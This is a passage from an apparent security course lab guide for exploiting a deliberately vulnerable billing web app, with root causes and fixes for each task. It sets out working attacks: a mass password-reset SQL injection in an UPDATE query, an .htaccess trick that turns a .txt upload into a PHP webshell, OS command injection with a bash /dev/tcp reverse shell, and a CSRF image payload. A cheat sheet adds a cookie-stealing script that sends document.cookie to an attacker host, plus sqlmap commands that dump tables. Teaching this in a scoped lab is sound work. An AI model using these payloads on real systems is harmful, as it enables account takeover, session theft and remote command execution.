![image](PASTE-SCREENSHOT-changed-tariff-rate.png)
![image](PASTE-SCREENSHOT-exposed-customer-count.png)

**What this reveals to an attacker:** Each weakness is modest alone; chained, they turn a public search box into full control of a billing platform - financial fraud (tariff manipulation), fraudulent invoicing, and bulk PII exposure. The report paragraph that matters to management is the chain and its quantified impact, not the first bug.

**Root cause / Fix:** The chain closes if *any* link is removed - parameterised queries, salted hashing, server-side authorization, or escaped output each break it.

**Submit:** Your chain write-up, a screenshot of the changed tariff rate, and the count of exposed customers.

### Task 15 - SQL Injection in Write Queries

**Where:** Burp Repeater, browser | **Graded:** Elective (choose 3) | **OWASP:** A03 Injection | **CWE:** CWE-89 | **ATT&CK:** T1190

> **Do this exercise LAST** - it rewrites every account in the shared database. Ask for `reset-lab` afterward if needed.

**Do:** Confirm the injectable `UPDATE` with a time-based probe, then run the mass takeover and verify from a private window.

**Probe** (the profile update concatenates every GET parameter; send in Repeater while logged in as a customer):
```
GET /home/profile/update?id=1&name=x&email=x&address=x' , name=name WHERE SLEEP(3)--%20- HTTP/1.1
```
A ~3s response confirms `address` is injectable inside the `UPDATE`.

**Exploit** (set every account's password in one request; `email` is UNIQUE so use MySQL's "last assignment wins" with `CONCAT('reset-',id)`):
```
GET /home/profile/update?id=1&name=x&email=x&address=Hacked', email=CONCAT('reset-',id), password=MD5('massown') WHERE 1=1--%20- HTTP/1.1
```
The server runs `UPDATE users SET ... email=CONCAT('reset-',id), password=MD5('massown') WHERE 1=1`. Verify in a private window with the normal Login form: `reset-3` / `massown`.

![image](PASTE-SCREENSHOT-sleep-timing-write-query.png)
![image](PASTE-SCREENSHOT-second-account-login.png)

**What this reveals to an attacker:** Injection in a write query is rarer to find (no output to reflect into) and far more dangerous - a `WHERE 1=1` that comments out the original `WHERE id='...'` turns one record's update into *every* record's update. From a plain customer login the attacker resets all 14 accounts' passwords at once: total customer-base takeover with no admin access required.

**Root cause:** Injection in the `WHERE`/`SET` clause removes the last limiting factor on the update.
**Fix:** Parameterised statements for both `SET` and `WHERE`; never build SQL from request parameters; keep the record id server-side.

**Submit:** Repeater's timing for the SLEEP probe and a screenshot of a second account logging in with the password you set.

### Task 16 - .htaccess Handler Hijacking

**Where:** text editor, browser | **Graded:** Elective (choose 3) | **OWASP:** A05 Security Misconfiguration | **CWE:** CWE-434 | **ATT&CK:** T1190, T1505.003

**Do:** Upload a one-line `.htaccess` and a PHP `note.txt` through the photo form (it only checks filenames, so both sail through), then execute the note as PHP.

```text
# nano .htaccess  → upload via Upload Photo
AddHandler application/x-httpd-php .txt
```
```php
# nano note.txt  → upload via Upload Photo
<?php echo shell_exec($_GET["cmd"]); ?>
```
```
http://192.168.77.80/uploads/note.txt?cmd=id
```

![image](PASTE-SCREENSHOT-htaccess-and-note-uploads.png)
![image](PASTE-SCREENSHOT-note-txt-cmd-id-output.png)

**What this reveals to an attacker:** When the upload directory honors per-directory Apache config (`AllowOverride` enabled), the attacker uploads their own configuration and redefines what counts as executable - here making every `.txt` run as PHP. Config files are rarely blacklisted, so even a hardened extension filter is bypassed: the `.htaccess` is the lever, and a plain-looking `.txt` note becomes a webshell. Root cause is still "scripts execute from the upload directory."

**Root cause:** The server applies uploaded config to the uploads directory; scripts execute there.
**Fix:** `AllowOverride None` for upload directories; never allow config uploads; keep uploads on a non-executing store.

**Submit:** Screenshots of both upload confirmations and of `note.txt?cmd=id` producing command output.

### Task 17 - OS Command Injection

**Where:** browser | **Tools:** `nc` for the reverse shell | **Graded:** Elective (choose 3) | **OWASP:** A03 Injection | **CWE:** CWE-78 (OS Command Injection) | **ATT&CK:** T1190, T1059 (Command and Scripting Interpreter)

**Do:** Run the metacharacter battery on the staff Diagnostics `host` field, use the injection to read a file, then open a reverse shell to Kali.

```bash
# baseline then battery (type into Host field, or /admin/tools/ping?host=)
127.0.0.1;id
127.0.0.1 && id
127.0.0.1 | id
127.0.0.1 `id`
127.0.0.1 $(id)
127.0.0.1; sleep 5        # timing probe

# file read + reverse shell
/admin/tools/ping?host=127.0.0.1;cat%20/var/www/electra/.env
127.0.0.1;bash -c 'bash -i >& /dev/tcp/<YOUR-KALI-IP>/4444 0>&1'    # with nc -lvnp 4444 listening
```

![image](PASTE-SCREENSHOT-id-via-host-field.png)
![image](PASTE-SCREENSHOT-command-injection-file-read.png)

**What this reveals to an attacker:** The Host field is concatenated onto a shell command (`shell_exec('ping -c 2 ' . $host)`), so `;` ends the ping and starts the attacker's command. Any metacharacter works, yielding command execution as the web-server user, file reads (`.env` again), and an interactive reverse shell back to Kali for hands-on-keyboard control. *(Note: the `ping` binary may print "Operation not permitted" inside the rootless container - the injected commands still run, which the `uid=` output proves.)*

**Root cause:** User input handed to `/bin/sh`.
**Fix:** Avoid the shell (use `exec` with an argument array), strict input allow-list (e.g. an IP-address regex), least privilege.

**Submit:** A screenshot of `id` output through the Host field and one file-read result.

### Task 18 - CSRF: The Free Extra Finding

**Where:** browser, Kali as web host | **Graded:** Elective (choose 3) | **OWASP:** A01 Broken Access Control | **CWE:** CWE-352 (Cross-Site Request Forgery) | **ATT&CK:** T1190

**Do:** Host a drive-by payload that edits a victim's profile and confirm the change lands with no click in eLECTRA. (The profile update is a GET and site-wide CSRF verification is disabled - see `app/Http/Middleware/VerifyCsrfToken.php` in the audit phase.)

```html
<img src="http://192.168.77.80/home/profile/update?id=3&address=Owned%20via%20CSRF&password=csrf123">
```
Have an authenticated customer visit the page (or demonstrate with your own session); the browser attaches the session cookie automatically and the change happens silently. Sanity-check in My Account / Burp history.

![image](PASTE-SCREENSHOT-csrf-payload-page.png)
![image](PASTE-SCREENSHOT-account-changed-no-click.png)

**What this reveals to an attacker:** Because a state change rides on a GET with no CSRF token, any website the victim visits can force their browser to edit (or take over) their eLECTRA account without their knowledge - no interaction with eLECTRA required. It compounds the IDOR of Task 6 into a remote, no-click attack.

**Root cause:** State change over GET with no CSRF token; CSRF middleware disabled.
**Fix:** CSRF tokens on all state changes, `SameSite` cookies, no writes via GET.

**Submit:** A screenshot of the payload page and of the changed account in My Account.

### Task 19 - Remediation Exercise  *(Optional Extra Credit)*

**Where:** source code, browser | **Graded:** Optional extra credit

**Do:** Pick any three findings, patch them in the app source, then re-run your own exploit against the patched app and show it failing. (`grep -rn "BUG:" app/` reveals the planted flaws - use it after writing up your findings.)

Strong picks and the one-line fix each demonstrates:
- **SQLi (Task 5/8/15)** → prepared statements (`User::where('email',$email)->first()`) - the `' OR '1'='1'#` payload becomes literal data.
- **Upload RCE (Task 7/13)** → allow-list extensions + content verification + non-executing store - the webshell is rejected or inert.
- **Stored XSS (Task 12)** → `{{ }}` output escaping + `HttpOnly` cookie - the cookie-stealer renders as text and JS cannot read the session.

![image](PASTE-SCREENSHOT-code-before-after.png)
![image](PASTE-SCREENSHOT-exploit-failing-after-fix.png)

**What this reveals (defender's view):** Closing the hole is the real skill. A handful of systemic fixes - prepared statements, output escaping, server-side authorization, upload allow-listing, `HttpOnly`, `APP_DEBUG=false`, generic errors - would neutralize the entire lab, which is the point: these are classes of bug, not one-off mistakes.

**Submit:** For each fix, the code before/after and the rerun evidence that the exploit now fails.

* * *

## Payload Cheat Sheet

Keep single quotes **out** of anything that must survive a SQL string on its way to an XSS sink.

| Goal              | Payload                                                              | Notes                              |
|-------------------|---------------------------------------------------------------------|------------------------------------|
| Always-true login | `' OR '1'='1'#`                                                     | `#` comments the rest of the line  |
| Comment styles    | `-- -` , `#` , `--%20`                                              | `--` needs a trailing space        |
| Pick a victim row | `' OR email='victim@x'#`                                            | targets one account                |
| Column count      | `' ORDER BY n-- -`                                                  | increase `n` until error           |
| UNION probe       | `' UNION SELECT NULL,...-- -`                                       | match the column count             |
| Error-based read  | `' AND EXTRACTVALUE(1,CONCAT(0x7e,VERSION()))-- -`                  | data in the error text             |
| Boolean blind     | `' AND SUBSTRING((SELECT password FROM admins LIMIT 1),1,1)='a'-- -`| one char at a time                 |
| Time blind        | `' AND IF(1=1,SLEEP(3),0)-- -`                                      | keep row count small               |
| XSS (quote-free)  | `<img src=x onerror=alert(1)>`                                      | survives the SQL string            |
| Cookie steal      | `<script>new Image().src="http://KALI/c="+document.cookie</script>` | needs a non-HttpOnly cookie        |
| Webshell          | `<?php echo shell_exec($_GET["cmd"]); ?>`                          | upload + request `?cmd=id`         |
| Cmd injection     | `127.0.0.1;id`                                                      | try `;` `\|` `` ` `` `$()`         |

**sqlmap quick reference**
```bash
sqlmap -u "http://t/lookup?connection=1" --batch --dbms=mysql          # detect
sqlmap -u "..." --batch --dbs                                          # enumerate
sqlmap -u "..." --batch -D electra -T users -C name,email,password --dump   # dump
sqlmap -u "..." --batch --technique=B                                  # boolean blind
sqlmap -u "..." --batch --technique=T                                  # time based
sqlmap -u "http://t/login" --data="email=a&password=b" -p email --batch --technique=E  # POST body
sqlmap -u "..." --cookie="laravel_session=..." --batch                 # authenticated
```

* * *

## Tech Journal Submission Checklist

- (Required) **Task 5** - customer dashboard as Marcus Holloway + staff Billing Console after the bypass (no password)
- (Required) **Task 10** - sqlmap injection-point block + one completed `--dump`
- (Required) **Task 13** - "File type not allowed: .php" message + `.phtml` shell running `id`
- (Choose 3) Three more attack tasks from Tasks 3-18, each with full evidence
- Every task documented with: exact payload/command, my own screenshots, an attacker-perspective paragraph, root cause, fix, and OWASP/CWE/(ATT&CK) mapping
- Prerequisites: Burp intercepting the lab URL (Task 1) + completed endpoint map and two information leaks (Task 2)
- (Optional extra credit) **Task 19** - before/after code for three fixes + the exploits failing afterward
- Scope respected: only `192.168.77.80` was touched; no data exfiltrated during the Task 14 damage assessment

* * *

## Questions / Reflection

**1. Why test in the raw HTTP response (view-source / Burp) instead of the rendered page?**

The rendered page is the browser's *interpretation* of the response, and it hides exactly what an attacker needs to see. A reflected canary might be escaped to `&lt;script&gt;` (safe) or echoed byte-for-byte (exploitable), and only view-source shows which. Redirects hide the real request: the profile update (Task 6) 302s to `/home`, so the GET carrying the tampered `id` flashes past in the address bar but sits plainly in Burp history. The golden signal in SQLi is a *difference* in status, length, or body between a normal value and a probe - differences you measure in the raw response, not by eyeballing a page that may render identically either way. The rule throughout the lab is that the browser is a convenience; the HTTP request/response is the truth.

**2. The lab has two upload forms that fail to the same RCE. How do their checks differ, and why does that matter?**

The document form (Task 7) trusts the **declared `Content-Type`** of the file part, which the browser always sets truthfully from the real file - so a browser upload of `shell.php` is rejected every time, and the only way through is to rewrite that one header in Burp. The photo form (Task 13) trusts the **filename** against a blacklist, so no Burp is needed at all: just pick a name the blacklist missed (`.phtml`). It matters because filters fail at different layers, which is why every upload is tested on all three axes (extension, declared type, content). It also shows why a blacklist is the wrong tool - the error message enumerates it, and `.phtml`/`.php5`/`.pht` slip past - while an allow-list plus content verification plus a non-executing store closes both forms at once.

**3. Which findings chain together, and why is the chain worth more than any single bug?**

Recon (Task 3) leaks staff credentials and the app map; blind SQLi (Task 9/10) dumps the `admins` hash; cracking (Task 11) yields the staff password; staff login unlocks rate manipulation, fraudulent billing, and bulk PII (Task 14). Separately, stored XSS (Task 12) plus a non-HttpOnly cookie is an independent path to the same staff access, and IDOR (Task 6) plus missing CSRF (Task 18) is a no-click customer takeover. Each bug is modest on its own - a search box, a forgotten file, a missing cookie flag - but chained they produce concrete business impact (financial fraud and a full customer-base compromise). A report that shows the chain and quantifies the impact is what makes the finding matter to management, versus a flat list of "a reflected XSS exists."

**4. Every injection finding here has the same root cause and the same fix. What is it, and why do WAFs/blacklists not substitute for it?**

String concatenation of user input into an interpreted language - SQL (Tasks 5, 8, 9, 10, 15), HTML (Tasks 4, 12), and the shell (Task 17) - is the single root cause, and the fix is to separate code from data: prepared statements with bound parameters for SQL, contextual output escaping for HTML, and `exec` with an argument array plus an allow-list for the shell. Done right, the payload can never be *parsed* as code; `' OR '1'='1'#` becomes a literal string that is searched for and not found. WAFs and blacklists only pattern-match known-bad input, so they are bypassed by novel encodings, comment tricks, and alternative extensions (exactly what the lab practises) - they raise the cost of an attack but never remove the vulnerability. The fix has to be at the point where data is parsed, not at a filter in front of it.

* * *

## Sources

- **OWASP Top 10 (2021)** - A01 Broken Access Control, A02 Cryptographic Failures, A03 Injection, A04 Insecure Design, A05 Security Misconfiguration, A07 Identification and Authentication Failures
- **CWE** - CWE-78, CWE-79, CWE-89, CWE-352, CWE-434, CWE-538, CWE-548, CWE-639, CWE-916, CWE-1004
- **MITRE ATT&CK** - T1190 (Exploit Public-Facing Application), T1505.003 (Web Shell), T1539 (Steal Web Session Cookie), T1110.002 (Password Cracking), T1078 (Valid Accounts), T1059 / T1059.007 (Command and Scripting Interpreter / JavaScript), T1083 (File and Directory Discovery)
- **Tools** - Burp Suite, sqlmap, john, hashcat, GTFOBins, `nc`, Firefox dev tools
- **Lab** - SEC-335 eLECTRA Exploitation Guide (course material)
